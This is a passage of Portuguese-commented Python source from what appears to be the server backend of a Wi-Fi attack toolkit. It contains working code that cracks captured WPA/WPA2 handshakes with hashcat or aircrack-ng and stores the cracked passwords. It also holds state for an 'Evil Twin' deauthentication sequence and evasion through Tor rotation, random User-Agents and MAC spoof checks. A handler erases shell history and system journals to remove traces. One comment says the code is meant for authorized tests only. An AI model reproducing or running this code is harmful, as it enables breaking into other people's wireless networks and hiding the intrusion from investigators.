                    tamanho = os.path.getsize(caminho)
                    linhas = sum(1 for _ in open(caminho, 'r', errors='ignore'))
                    disponiveis[nome] = {
                        "caminho": caminho,
                        "tamanho_mb": round(tamanho / (1024 * 1024), 2),
                        "senhas": linhas,
                        "disponivel": True
                    }

            self._json({"ok": True, "wordlists": disponiveis})
        except Exception as e:
            self._erro(500, f"Erro ao listar wordlists: {e}")

    def _get_wordlist_seletor(self, qs):
        """Auto-seleciona wordlist otimizada para uma senha."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            senha_alvo = (qs.get("senha") or [""])[0]
            selector = WordlistSelector()
            recomendacao = selector.selecionar_wordlist_otimizada(
                senha_alvo=senha_alvo or None,
                velocidade_prioridade=False
            )
            self._json({"ok": True, "recomendacao": recomendacao})
        except Exception as e:
            self._erro(500, f"Erro na seleção: {e}")

    def _post_wordlist_cache_memoria(self, d, tok):
        """Carrega wordlist em cache de memória."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            nome = d.get("nome")
            if not nome:
                return self._erro(400, "Campo 'nome' obrigatório")

            orchestrator = WordlistMasterOrchestrator()
            caminho = orchestrator.wordlists_disponiveis.get(nome)
            if not caminho:
                return self._erro(400, f"Wordlist desconhecida: {nome}")

            senhas = orchestrator.cache.cache_em_memoria(nome, caminho)
            stats = orchestrator.cache.listar_cache_stats()

            self._json({
                "ok": True,
                "wordlist": nome,
                "carregado": senhas is not None,
                "senhas": len(senhas) if senhas else 0,
                "cache_stats": stats
            })
        except Exception as e:
            self._erro(500, f"Erro ao carregar em cache: {e}")

    def _post_wordlist_cache_disco(self, d, tok):
        """Copia wordlist para cache em disco."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            nome = d.get("nome")
            formato = d.get("formato", "pickle")
            if not nome:
                return self._erro(400, "Campo 'nome' obrigatório")

            orchestrator = WordlistMasterOrchestrator()
            caminho = orchestrator.wordlists_disponiveis.get(nome)
            if not caminho:
                return self._erro(400, f"Wordlist desconhecida: {nome}")

            cache_path = orchestrator.cache.cache_em_disco(nome, caminho, formato=formato)
            stats = orchestrator.cache.listar_cache_stats()

            self._json({
                "ok": True,
                "wordlist": nome,
                "cacheado": cache_path is not None,
                "cache_path": str(cache_path) if cache_path else None,
                "cache_stats": stats
            })
        except Exception as e:
            self._erro(500, f"Erro ao cachear em disco: {e}")

    def _get_wordlist_cache_stats(self, qs):
        """Obtém estatísticas do cache."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            orchestrator = WordlistMasterOrchestrator()
            stats = orchestrator.cache.listar_cache_stats()
            self._json({"ok": True, "cache_stats": stats})
        except Exception as e:
            self._erro(500, f"Erro ao obter stats: {e}")

    def _post_wordlist_cache_limpar(self, d, tok):
        """Limpa cache manualmente."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            tipo = d.get("tipo", "todos")
            orchestrator = WordlistMasterOrchestrator()
            resultado = orchestrator.cache.limpar_cache(tipo=tipo)
            self._json({"ok": True, "limpeza": resultado})
        except Exception as e:
            self._erro(500, f"Erro ao limpar cache: {e}")

    def _post_wordlist_validar(self, d, tok):
        """Valida integridade de wordlist."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            nome = d.get("nome")
            if not nome:
                return self._erro(400, "Campo 'nome' obrigatório")

            orchestrator = WordlistMasterOrchestrator()
            caminho = orchestrator.wordlists_disponiveis.get(nome)
            if not caminho:
                return self._erro(400, f"Wordlist desconhecida: {nome}")

            resultado = orchestrator.validator.validar_integridade(caminho)
            self._json({"ok": True, "validacao": resultado})
        except Exception as e:
            self._erro(500, f"Erro na validação: {e}")

    def _post_wordlist_duplicatas(self, d, tok):
        """Detecta duplicatas em wordlist."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            nome = d.get("nome")
            amostra_pct = d.get("amostra_pct", 100)
            if not nome:
                return self._erro(400, "Campo 'nome' obrigatório")

            orchestrator = WordlistMasterOrchestrator()
            caminho = orchestrator.wordlists_disponiveis.get(nome)
            if not caminho:
                return self._erro(400, f"Wordlist desconhecida: {nome}")

            resultado = orchestrator.validator.detectar_duplicatas(
                caminho, amostra_pct=amostra_pct
            )
            self._json({"ok": True, "duplicatas": resultado})
        except Exception as e:
            self._erro(500, f"Erro ao detectar duplicatas: {e}")

    def _post_wordlist_cobertura(self, d, tok):
        """Mede cobertura da wordlist contra senhas conhecidas."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            nome = d.get("nome")
            senhas_conhecidas = d.get("senhas", [])
            if not nome:
                return self._erro(400, "Campo 'nome' obrigatório")

            orchestrator = WordlistMasterOrchestrator()
            caminho = orchestrator.wordlists_disponiveis.get(nome)
            if not caminho:
                return self._erro(400, f"Wordlist desconhecida: {nome}")

            resultado = orchestrator.validator.medir_cobertura(caminho, senhas_conhecidas)
            self._json({"ok": True, "cobertura": resultado})
        except Exception as e:
            self._erro(500, f"Erro ao medir cobertura: {e}")

    def _post_wordlist_auto_selecionar_carregar(self, d, tok):
        """Auto-seleciona e carrega wordlist otimizada."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            senha_alvo = d.get("senha")
            orchestrator = WordlistMasterOrchestrator()
            resultado = orchestrator.auto_selecionar_e_carregar(
                senha_alvo=senha_alvo,
                paralelizar=False
            )
            self._json({"ok": True, "resultado": resultado})
        except Exception as e:
            self._erro(500, f"Erro na auto-seleção: {e}")

    def _get_wordlist_relatorio(self, qs):
        """Gera relatório completo de wordlists."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            orchestrator = WordlistMasterOrchestrator()
            relatorio = orchestrator.relatorio_completo()
            self._json({"ok": True, "relatorio": relatorio})
        except Exception as e:
            self._erro(500, f"Erro ao gerar relatório: {e}")

    def _get_gpu_stats(self, qs):
        """Obtém estatísticas em tempo real da GPU"""
        try:
            temp = 0
            util = 0
            vram_usado = 0
            vram_total = 0
            potencia = 0

            try:
                # Temperatura e Utilização
                resultado = subprocess.run(
                    ["nvidia-smi", "--query-gpu=temperature.gpu,utilization.gpu,memory.used,memory.total,power.draw", "--format=csv,noheader,nounits"],
                    capture_output=True,
                    text=True,
                    timeout=2
                )
                if resultado.returncode == 0:
                    partes = resultado.stdout.strip().split(",")
                    if len(partes) >= 2:
                        temp = int(float(partes[0].strip()))
                        util = int(float(partes[1].strip()))
                    if len(partes) >= 4:
                        vram_usado = int(float(partes[2].strip()))
                        vram_total = int(float(partes[3].strip()))
                    if len(partes) >= 5:
                        potencia = float(partes[4].strip())
            except:
                pass

            stats = {
                "ok": True,
                "gpu_temp": temp,
                "gpu_util": util,
                "vram_usado": vram_usado,
                "vram_total": vram_total,
                "potencia": potencia,
                "timestamp": time.time()
            }
            self._json(stats)
        except Exception as e:
            self._erro(500, f"Erro ao obter stats GPU: {e}")

    # User-Agents aleatórios para evitar fingerprinting
    USER_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15",
        "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    ]

    def _get_random_user_agent(self):
        """Retorna User-Agent aleatório para evitar fingerprinting"""
        return secrets.choice(self.USER_AGENTS)

    def _post_rotacionar_tor(self, d, tok):
        """Rotaciona para novo nó Tor (novo IP)"""
        try:
            subprocess.run(["sudo", "systemctl", "restart", "tor"],
                         timeout=10, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(3)

            # Verificar novo IP
            try:
                response = subprocess.check_output(
                    ["curl", "-s", "--max-time", "10", "https://check.torproject.org/api/ip"],
                    text=True, timeout=15, stderr=subprocess.DEVNULL
                )
                data = json.loads(response)
                novo_ip = data.get("IP", "?")
                self._json({"sucesso": True, "msg": f"✅ Novo nó Tor ativado - IP: {novo_ip}"})
            except:
                self._json({"sucesso": True, "msg": "✅ Novo nó Tor ativado"})
        except Exception as e:
            self._erro(f"Erro ao rotacionar Tor: {e}", 500)

    def _post_desativar_vpn(self, d, tok):
        """Desativa VPN e limpa rastros"""
        try:
            # 1. Parar Tor
            subprocess.Popen(["sudo", "systemctl", "stop", "tor"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            # 2. Limpar logs
            subprocess.Popen(["bash", "-c", "history -c; cat /dev/null > ~/.bash_history"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.Popen(["sudo", "journalctl", "--vacuum=time=1d"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.Popen(["sudo", "ip", "neigh", "flush", "all"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            self._json({"sucesso": True, "msg": "VPN desativada - Limpeza realizada"})
        except Exception as e:
            self._erro(str(e), 500)

    def _post_testar_vpn(self, d, tok):
        """TESTE DE SEGURANÇA: Lança ataque de teste e verifica se está protegido
        Se SEGURO ✅ → Ativa VPN automaticamente
        Se INSEGURO ❌ → Bloqueia ativação"""
        try:
            testes = {}
            vulnerabilidades = []

            # TESTE 1: Verificar IP via múltiplas fontes (detecta IP real)
            ips_detectados = set()
            try:
                for url in ["https://api.ipify.org?format=json", "https://ipinfo.io/ip"]:
                    try:
                        resp = subprocess.check_output(
                            ["curl", "-s", "--max-time", "5", url],
                            text=True, stderr=subprocess.DEVNULL
                        )
                        if url.endswith("format=json"):
                            ip = json.loads(resp).get("ip", "")
                        else:
                            ip = resp.strip()
                        if ip:
                            ips_detectados.add(ip)
                    except:
                        pass

                if len(ips_detectados) > 1:
                    testes["ip_leak"] = f"🔴 VAZAMENTO: {len(ips_detectados)} IPs diferentes detectados"
                    vulnerabilidades.append("ip_leak")
                elif ips_detectados:
                    testes["ip_leak"] = f"✅ IP único: {list(ips_detectados)[0]}"
                else:
                    testes["ip_leak"] = "⚠️ Não foi possível verificar"
            except:
                testes["ip_leak"] = "⚠️ Erro no teste"

            # TESTE 2: Verificar Headers (User-Agent, Accept-Language, etc)
            try:
                resp = subprocess.check_output(
                    ["curl", "-s", "-I", "--max-time", "5", "https://httpbin.org/headers"],
                    text=True, stderr=subprocess.DEVNULL
                )
                if "Mozilla" in resp or "Chrome" in resp or "Firefox" in resp:
                    testes["headers"] = "🔴 VAZAMENTO: Browser fingerprint detectado"
                    vulnerabilidades.append("headers")
                else:
                    testes["headers"] = "✅ Headers genéricos"
            except:
                testes["headers"] = "⚠️ Erro no teste"

            # TESTE 3: Verificar Tor (deve estar ATIVO)
            try:
                resp = subprocess.check_output(
                    ["curl", "-s", "--max-time", "10", "https://check.torproject.org/api/ip"],
                    text=True, stderr=subprocess.DEVNULL
                )
                data = json.loads(resp)
                if data.get("is_tor"):
                    testes["tor"] = "✅ Tor ATIVO - Protegido"
                else:
                    testes["tor"] = "🔴 VAZAMENTO: Tor NÃO está ativo!"
                    vulnerabilidades.append("tor_inactive")
            except:
                testes["tor"] = "⚠️ Erro ao verificar"

            # TESTE 4: Verificar DNS Leak
            try:
                dns_resp = subprocess.check_output(
                    ["nslookup", "leaktest.example.com"],
                    text=True, stderr=subprocess.DEVNULL
                )
                if "8.8.8.8" in dns_resp or "1.1.1.1" in dns_resp:
                    testes["dns"] = "🔴 VAZAMENTO: DNS público detectado"
                    vulnerabilidades.append("dns_leak")
                else:
                    testes["dns"] = "✅ DNS privado"
            except:
                testes["dns"] = "⚠️ Erro no teste"

            # TESTE 5: Verificar MAC (deve estar alterado)
            try:
                mac_output = subprocess.check_output(["ip", "link", "show", "wlan0"],
                                                    text=True, stderr=subprocess.DEVNULL)
                mac = [l.split()[-1] for l in mac_output.split('\n') if 'link/ether' in l]
                if mac and mac[0] != "40:a5:ef:5e:17:ef":  # MAC original
                    testes["mac"] = f"✅ MAC alterado: {mac[0]}"
                else:
                    testes["mac"] = "🔴 VAZAMENTO: MAC original detectado"
                    vulnerabilidades.append("mac_leak")
            except:
                testes["mac"] = "⚠️ Erro no teste"

            # DECISÃO FINAL: ATIVAR OU BLOQUEAR?
            if vulnerabilidades:
                self._json({
                    "sucesso": False,
                    "protegido": False,
                    "msg": f"🔴 INSEGURO: {len(vulnerabilidades)} vazamentos detectados!",
                    "vulnerabilidades": vulnerabilidades,
                    "testes": testes
                })
            else:
                # ✅ SEGURO! Ativar VPN automaticamente
                try:
                    # Executar ativação de VPN
                    script_path = os.path.join(os.path.dirname(__file__), "seguranca_avancada.sh")
                    if os.path.exists(script_path):
                        subprocess.run(["bash", script_path, "wlan0"],
                                     capture_output=True, timeout=30)

                    # Ativar Tor
                    subprocess.Popen(["sudo", "systemctl", "start", "tor"],
                                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    time.sleep(2)

                    self._json({
                        "sucesso": True,
                        "protegido": True,
                        "msg": "✅ SEGURO! VPN ATIVADA AUTOMATICAMENTE",
                        "testes": testes
                    })
                except Exception as e:
                    self._json({
                        "sucesso": False,
                        "protegido": True,
                        "msg": f"⚠️ Teste passou mas erro ao ativar: {str(e)[:50]}",
                        "testes": testes
                    })
        except Exception as e:
            self._erro(str(e), 500)

    def _post_ligar_escuta_root(self, d, tok):
        """Reinicia servidor com ROOT + ativa MODO MONITOR"""
        try:
            script_path = str(pasta_area_de_trabalho() / "projeto_final" / "ligar_escuta_root.sh")
            if not os.path.exists(script_path):
                return self._erro(f"Script não encontrado: {script_path}", 404)

            # Executar script em background
            subprocess.Popen(["bash", script_path],
                           stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL)

            self._json({"sucesso": True, "msg": "🔄 Servidor reiniciando - aguarde 3 segundos"})
        except Exception as e:
            self._erro(str(e), 500)

    def _post_ligar(self, d, tok):
        """LIGAR servidor (executa script LIGAR_ESCUTA_COM_GPU.desktop)"""
        try:
            script_path = str(pasta_area_de_trabalho() / "projeto_final" / "ligar_escuta_root.sh")
            if not os.path.exists(script_path):
                return self._erro(f"Script não encontrado: {script_path}", 404)

            subprocess.Popen(["bash", script_path],
                           stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL)

            self._json({"sucesso": True, "msg": "🟢 Servidor LIGANDO...", "status": "ligando"})
        except Exception as e:
            self._erro(str(e), 500)

    def _post_desligar(self, d, tok):
        """DESLIGAR servidor (mata processo e religa automaticamente em background robusto)"""
        try:
            self._json({"sucesso": True, "msg": "🔴 Servidor DESLIGADO. Religando em 3 segundos...", "status": "desligando"})

            # RÁPIDO: usar os.system() com nohup para garantir que roda
            script_path = str(pasta_area_de_trabalho() / "projeto_final" / "desligar_e_religar.sh")
            os.system(f"nohup bash {script_path} >/dev/null 2>&1 &")

        except Exception as e:
            self._erro(str(e), 500)


# 📊 CALCULAR ESTIMATIVA DE TEMPO DE ATAQUE
def calcular_estimativa_tempo_ataque(tipo_criptografia="WPA2", wordlist_path="/usr/share/wordlists/rockyou.txt"):
    """
    Calcula estimativa de tempo para quebrar senha WPA/WPA2/WPA3

    Fórmula: tempo_segundos = total_senhas / velocidade_tps

    Velocidades típicas (RTX 3060):
    - WPA2 (modo 2500): ~50.000 tries/seg
    - WPA3 (modo 22000): ~10.000 tries/seg
    """
    try:
        # Mapear criptografia para velocidade (tries/segundo)
        velocidades = {
            "WPA": 50000,      # WPA2
            "WPA2": 50000,
            "WPA3": 10000,
            "OPEN": 0,         # Sem criptografia, não precisa quebrar
        }

        tipo_norm = str(tipo_criptografia or "WPA2").upper().strip()
        velocidade_tps = velocidades.get(tipo_norm, 50000)  # Default WPA2

        if velocidade_tps == 0:
            return 0, "Sem criptografia"

        # Contar linhas da wordlist
        total_senhas = 0
        try:
            if os.path.exists(wordlist_path):
                with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
                    total_senhas = sum(1 for _ in f)
        except:
            total_senhas = 14344392  # rockyou.txt padrão

        # Calcular tempo em segundos
        tempo_segundos = int(total_senhas / velocidade_tps) if velocidade_tps > 0 else 0

        # Formatar em minutos e segundos
        minutos = tempo_segundos // 60
        segundos = tempo_segundos % 60

        if minutos > 60:
            horas = minutos // 60
            minutos = minutos % 60
            tempo_fmt = f"{horas}h {minutos}m {segundos}s"
        elif minutos > 0:
            tempo_fmt = f"{minutos}m {segundos}s"
        else:
            tempo_fmt = f"{segundos}s"

        return tempo_segundos, tempo_fmt
    except Exception as e:
        return 0, "N/A"


def _salvar_senha_quebrada(bssid, ssid, senha, metodo, tempo_segundos):
    """Salva senha quebrada em JSON e TXT, e adiciona ao histórico"""
    global _SENHAS_QUEBRADAS, _SENHAS_QUEBRADAS_TRAVA

    try:
        # Dados da senha quebrada
        timestamp_iso = agora_iso()
        registro = {
            "timestamp": timestamp_iso,
            "bssid": bssid,
            "ssid": ssid or "(desconhecido)",
            "senha": senha,
            "metodo": metodo,
            "tempo_segundos": tempo_segundos,
            "status": "sucesso"
        }

        # Adicionar ao histórico em memória
        with _SENHAS_QUEBRADAS_TRAVA:
            _SENHAS_QUEBRADAS.append(registro)

        # Caminho para salvar arquivos
        pasta_trabalho = pasta_area_de_trabalho()
        pasta_trabalho.mkdir(parents=True, exist_ok=True)

        arquivo_json = pasta_trabalho / "senhas_quebradas.json"
        arquivo_txt = pasta_trabalho / "senhas_quebradas.txt"

        # Salvar JSON (append para múltiplas senhas)
        senhas_json = []
        if arquivo_json.exists():
            try:
                senhas_json = json.loads(arquivo_json.read_text(encoding="utf-8"))
            except:
                senhas_json = []

        senhas_json.append(registro)
        arquivo_json.write_text(json.dumps(senhas_json, ensure_ascii=False, indent=2), encoding="utf-8")
        ajustar_dono(arquivo_json)

        # Salvar TXT (append para múltiplas senhas)
        linhas_txt = []
        if arquivo_txt.exists():
            linhas_txt = arquivo_txt.read_text(encoding="utf-8").strip().split("\n")

        linhas_txt.append("")
        linhas_txt.append("=" * 60)
        linhas_txt.append(f"Timestamp: {timestamp_iso}")
        linhas_txt.append(f"BSSID: {bssid}")
        linhas_txt.append(f"SSID: {ssid or '(desconhecido)'}")
        linhas_txt.append(f"🔑 SENHA: {senha}")
        linhas_txt.append(f"Método: {metodo}")
        linhas_txt.append(f"Tempo: {tempo_segundos}s")
        linhas_txt.append(f"Status: sucesso")
        linhas_txt.append("=" * 60)

        arquivo_txt.write_text("\n".join(linhas_txt) + "\n", encoding="utf-8")
        # 🔒 FIX #2: Proteger arquivo com permissões 0o600 (somente proprietário)
        os.chmod(str(arquivo_txt), 0o600)
        ajustar_dono(arquivo_txt)

        return True
    except Exception as e:
        print(f"❌ Erro ao salvar senha: {e}")
        return False


# =============================================================================
#  QUEBRA OFFLINE DE WPA/WPA2
#  Usa apenas capturas já gravadas pelo próprio app (sem deauth/injeção).
#  Destinado a redes próprias ou testes autorizados.
# =============================================================================

WORDLIST_PADRAO = "/usr/share/wordlists/rockyou.txt"
QUEBRA_TIMEOUT_S = 3600
_REGEX_BSSID = re.compile(r"[0-9A-F]{2}(?::[0-9A-F]{2}){5}")
_QUEBRA_TRAVA = threading.Lock()
_QUEBRA = {"ativo": False, "estado": "ocioso", "log": "", "senha": None, "pronto": False,
           "erro": None, "bssid": None, "proc": None, "arquivo": None}

# ----------------------------------------------------------------------
# Estado da SEQUÊNCIA WPA2 em tempo real (aba "Evil"): Deauth → Handshake → Crack
# ✅ FIX #8: Adicionar suporte para armazenar senhas quebradas do Evil Twin
# ----------------------------------------------------------------------
_SEQ_TRAVA = threading.Lock()
_SEQ = {"ativo": False, "etapa": 0, "progresso": 0, "log": "",
        "status": "aguardando", "resultado": None, "bssid": None,
        "ssid": None, "canal": None, "tempo_inicio": 0.0,
        "etapa_inicio": 0.0, "etapa_dur": 1.0,
        "senha_encontrada": None, "deauth_sent": 0, "hashcat_speed": 0,
        "timestamp_encontrada": None, "opcao": None}

# 🔥 BRUTE FORCE: Estado global em tempo real (monitor 30s)
_BF_TRAVA = threading.Lock()
_BF = {"ativo": False, "wordlist": "", "tentativas": 0, "total_tentativas": 0,
       "velocidade_tps": 0, "progresso_pct": 0, "tempo_restante": 0,
       "tempo_decorrido": 0, "tempo_inicio": 0.0, "senhas_encontradas": [],
       "status": "aguardando", "ssid": "", "bssid": "", "arquivo_cap": "",
       "gpu_temp": 0, "gpu_util": 0, "vram_usado": 0, "vram_total": 12288, "potencia": 0}

# ✅ FIX #8: Histórico de senhas quebradas pelo Evil Twin (Opção A/B)
_SENHAS_QUEBRADAS_TRAVA = threading.Lock()
_SENHAS_QUEBRADAS = []  # Lista de dicts: {"timestamp": "", "bssid": "", "ssid": "", "senha": "", "metodo": "A|B", "tempo_segundos": 0}

# ============================================================================
# ✅ CAMADA 7-8: Criptografia AES + Auditoria
# ============================================================================
_CRYPTO = None
_AUDIT = None

def _init_crypto_and_audit():
    """Inicializa gerenciadores de criptografia e auditoria"""
    global _CRYPTO, _AUDIT

    if not _CRYPTO_DISPONIVEL:
        return

    try:
        # Criptografia para arquivo de senhas
        SENHAS_ARQUIVO = "/tmp/senhas_quebradas.bin"
        _CRYPTO = CryptoManager.from_env()

        # Auditoria
        AUDITORIA_ARQUIVO = "/tmp/auditoria_brute_force.jsonl"
        _AUDIT = AuditLogger(AUDITORIA_ARQUIVO)

        logging.info(f"✓ Criptografia iniciada (arquivo: {SENHAS_ARQUIVO})")
        logging.info(f"✓ Auditoria iniciada (arquivo: {AUDITORIA_ARQUIVO})")
    except Exception as e:
        logging.error(f"Erro ao inicializar camadas 7-8: {e}")


def _audit_log(acao, usuario="", bssid="", ssid="", resultado="", detalhes=""):
    """Registra evento em auditoria"""
    if _AUDIT:
        try:
            _AUDIT.log(acao, usuario=usuario, bssid=bssid, ssid=ssid,
                      resultado=resultado, detalhes=detalhes)
        except Exception as e:
            logging.warning(f"Erro ao registrar auditoria: {e}")


def _criptografar_senha(senha):
    """Criptografa e salva uma senha"""
    if _CRYPTO:
        try:
            SENHAS_ARQUIVO = "/tmp/senhas_quebradas.bin"
            _CRYPTO.save_encrypted_password(senha, SENHAS_ARQUIVO)
        except Exception as e:
            logging.warning(f"Erro ao criptografar senha: {e}")


def _seq_reset(bssid, ssid=None, canal=None):
    with _SEQ_TRAVA:
        _SEQ.update(ativo=True, etapa=0, progresso=0, log="",
                    status="aguardando", resultado=None, bssid=bssid,
                    ssid=ssid, canal=canal, tempo_inicio=time.time(),
                    etapa_inicio=time.time(), etapa_dur=1.0,
                    senha_encontrada=None, deauth_sent=0, hashcat_speed=0,
                    timestamp_encontrada=None)


def _seq_log(msg):
    ts = time.strftime("%H:%M:%S")
    with _SEQ_TRAVA:
        linhas = _SEQ["log"].split("\n") if _SEQ["log"] else []
        linhas.append(f"[{ts}] {msg}")
        _SEQ["log"] = "\n".join(linhas[-50:])  # mantém só as últimas 50 linhas


def _seq_etapa(n, dur):
    """Marca o início de uma etapa (1=Deauth, 2=Handshake, 3=Crack) e sua duração esperada."""
    with _SEQ_TRAVA:
        _SEQ.update(etapa=n, status="em_andamento", progresso=0,
                    etapa_inicio=time.time(), etapa_dur=max(float(dur), 0.1))


def _seq_set(**kw):
    with _SEQ_TRAVA:
        _SEQ.update(kw)


def _seq_ticker():
    """Interpola o progresso da etapa atual pelo tempo decorrido (barras suaves)."""
    while True:
        with _SEQ_TRAVA:
            if not _SEQ["ativo"]:
                return
            if _SEQ["status"] == "em_andamento":
                dec = time.time() - _SEQ["etapa_inicio"]
                pct = int(min(95, dec / _SEQ["etapa_dur"] * 100))
                if pct > _SEQ["progresso"]:
                    _SEQ["progresso"] = pct
        time.sleep(0.5)


def _quebra_bin(nome):
    """Localiza a ferramenta no PATH ou na instalação local do hcxtools."""
    # pasta_area_de_trabalho() respeita o usuário real quando o servidor roda com sudo
    local = pasta_area_de_trabalho().parent / "hcxtools-local" / "usr" / "bin" / nome
    return shutil.which(nome) or (str(local) if local.is_file() else None)


def _quebra_set(**kw):
    with _QUEBRA_TRAVA:
        _QUEBRA.update(kw)


def _quebra_log(linha):
    with _QUEBRA_TRAVA:
        _QUEBRA["log"] = (_QUEBRA["log"] + linha.rstrip() + "\n")[-4000:]


def _quebra_executar(cmd, timeout=QUEBRA_TIMEOUT_S):
    """Executa um processo registrando a saída no status. Devolve (linhas, código de saída)."""
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                            text=True, bufsize=1, errors="replace")
    _quebra_set(proc=proc)
    relogio = threading.Timer(timeout, proc.kill)
    relogio.start()
    saida = []
    try:
        for linha in proc.stdout:
            saida.append(linha)
            _quebra_log(linha)
        proc.wait()
    finally:
        relogio.cancel()
        _quebra_set(proc=None)
    return saida, proc.returncode


def _quebra_worker(bssid, captura, wordlist):
    tmp = Path(tempfile.mkdtemp(prefix="quebra_wpa_"))
    try:
        hcx = _quebra_bin("hcxpcapngtool")
        if not hcx:
            raise RuntimeError("hcxpcapngtool não encontrado (instale o hcxtools)")

        # 📊 FEEDBACK: Início da conversão .pcap
        tamanho_cap = captura.stat().st_size / (1024 * 1024)
        _quebra_log(f"\n{'='*60}")
        _quebra_log(f"🔄 CONVERSÃO .PCAP → HCCAPX")
        _quebra_log(f"📁 Arquivo: {captura.name}")
        _quebra_log(f"📊 Tamanho: {tamanho_cap:.2f}MB")
        _quebra_log(f"🔍 Extraindo handshakes/PMKID para {bssid}...")
        _quebra_log(f"{'='*60}\n")

        # 1) Extrai handshakes/PMKID da captura e mantém só o BSSID alvo
        inicio = time.time()
        _quebra_executar([hcx, "-o", str(tmp / "todos.22000"), str(captura)], timeout=600)
        duracao = time.time() - inicio

        mac = bssid.replace(":", "").lower()
        arq = tmp / "todos.22000"

        # 📊 FEEDBACK: Resultado da conversão
        if arq.exists():
            tamanho_hccapx = arq.stat().st_size / (1024 * 1024)
            _quebra_log(f"🟢 CONVERSÃO OK: {tamanho_hccapx:.2f}MB em {duracao:.1f}s")
        else:
            _quebra_log(f"⚠️ Arquivo .22000 não criado")

        linhas = []
        if arq.exists():
            for l in arq.read_text(errors="replace").splitlines():
                campos = l.split("*")
                if l.startswith("WPA*") and len(campos) > 3 and campos[3] == mac:
                    linhas.append(l)

        if not linhas:
            raise RuntimeError(f"Nenhum handshake/PMKID de {bssid} em {captura.parent.name}")

        # 📊 FEEDBACK: Handshakes encontrados
        _quebra_log(f"🔑 Handshakes encontrados: {len(linhas)}")
        _quebra_log(f"{'='*60}\n")
        alvo = tmp / "alvo.22000"
        alvo.write_text("\n".join(linhas) + "\n")
        # 2) Quebra offline: hashcat (modo 22000) ou, se ausente, aircrack-ng
        senha = None
        _quebra_set(estado="quebrando")
        hashcat = _quebra_bin("hashcat")
        if hashcat:
            pot = tmp / "pot.txt"
            saida, rc = _quebra_executar([hashcat, "-m", "22000", "-a", "0", "--status", "--status-timer", "10",
                                          "--potfile-path", str(pot), str(alvo), wordlist])
            if rc not in (0, 1):  # 0 = achou, 1 = dicionário esgotado
                raise RuntimeError(f"hashcat falhou (código {rc}): {(saida or ['sem saída'])[-1].strip()}")
            if pot.exists():
                # o hashcat grava "<hash normalizado>:<senha>"; o hash não tem ":", então split no primeiro
                for l in pot.read_text(errors="replace").splitlines():
                    if ":" in l:
                        senha = l.split(":", 1)[1]
                        break
                if senha and senha.startswith("$HEX[") and senha.endswith("]"):
                    senha = bytes.fromhex(senha[5:-1]).decode("utf-8", errors="replace")
        else:
            aircrack = shutil.which("aircrack-ng")
            if not aircrack:
                raise RuntimeError("hashcat e aircrack-ng não encontrados")
            saida, _ = _quebra_executar([aircrack, "-w", wordlist, "-b", bssid, str(captura)])
            for l in saida:
                m = re.search(r"KEY FOUND! \[ (.*) \]", l)
                if m:
                    senha = m.group(1)
        resultado_arq = captura.parent / f"quebra_{mac}.txt"
        resultado_arq.write_text(
            f"BSSID: {bssid}\nCaptura: {captura.name}\nResultado: {senha or 'senha não encontrada no dicionário'}\n",
            encoding="utf-8")
        _quebra_set(arquivo=str(resultado_arq), estado="encontrada" if senha else "nao_encontrada", senha=senha, pronto=True,
                    erro=None if senha else "Senha não encontrada no dicionário")
    except Exception as e:
        _quebra_set(estado="erro", erro=str(e), pronto=True)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
        _quebra_set(ativo=False, proc=None)


# =============================================================================
#  MODOS DE EXECUÇÃO
# =============================================================================


def modo_offline(args, log):
    an = Analisador(args.max_pacotes)
    cap = GerenciadorCaptura(an, args.pasta_base, log)
    cap.analisar_arquivo(args.analisar_pcap, gravar=False)
    f = FiltroExibicao(args.filtro or "")
    pk, _ = an.consultar(f if f.arvore else None, None, 0, 10 ** 7, recentes=False, com_hex=True)
    if args.saida:
